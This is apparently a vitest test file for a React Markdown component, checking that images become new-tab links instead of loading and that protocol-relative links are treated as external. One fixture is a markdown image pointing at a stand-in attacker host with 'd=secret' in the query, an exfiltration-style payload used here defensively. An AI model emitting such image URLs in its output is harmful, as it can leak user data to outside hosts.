import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { Markdown } from "./markdown";

describe("Markdown images", () => {
  it("never loads an image: it becomes a link that opens in a new tab", () => {
    const html = renderToStaticMarkup(
      <Markdown>{"![the chart](https://attacker.example/?d=secret)"}</Markdown>,
    );
    expect(html).not.toContain("<img");
    expect(html).toMatch(
      /<a href="https:\/\/attacker\.example\/\?d=secret"[^>]*target="_blank"[^>]*rel="noopener noreferrer nofollow"[^>]*>Image: the chart<\/a>/,
    );
  });
});

describe("Markdown links and headings", () => {
  it("opens a protocol-relative link in a new tab, not as an in-app link", () => {
    expect(
      renderToStaticMarkup(<Markdown>{"[x](//attacker.example/p)"}</Markdown>),
    ).toMatch(
      /<a href="\/\/attacker\.example\/p"[^>]*target="_blank"[^>]*rel="noopener noreferrer"/,
    );
    expect(
      renderToStaticMarkup(<Markdown>{"[x](/\\attacker.example/p)"}</Markdown>),
    ).toMatch(
      /<a href="[^"]*attacker\.example\/p"[^>]*target="_blank"[^>]*rel="noopener noreferrer"/,
    );

    const local = renderToStaticMarkup(
      <Markdown>{"[x](/policies/x)"}</Markdown>,
    );
    expect(local).toMatch(/<a [^>]*href="\/policies\/x"/);
    expect(local).not.toContain("target=");

    const heading = renderToStaticMarkup(<Markdown>{"# Title"}</Markdown>);
    expect(heading).not.toContain("<h1");
    expect(heading).toMatch(
      /<h2 class="mt-10 mb-3 text-xl font-semibold tracking-tight first:mt-0"[^>]*>Title</,
    );
  });
});
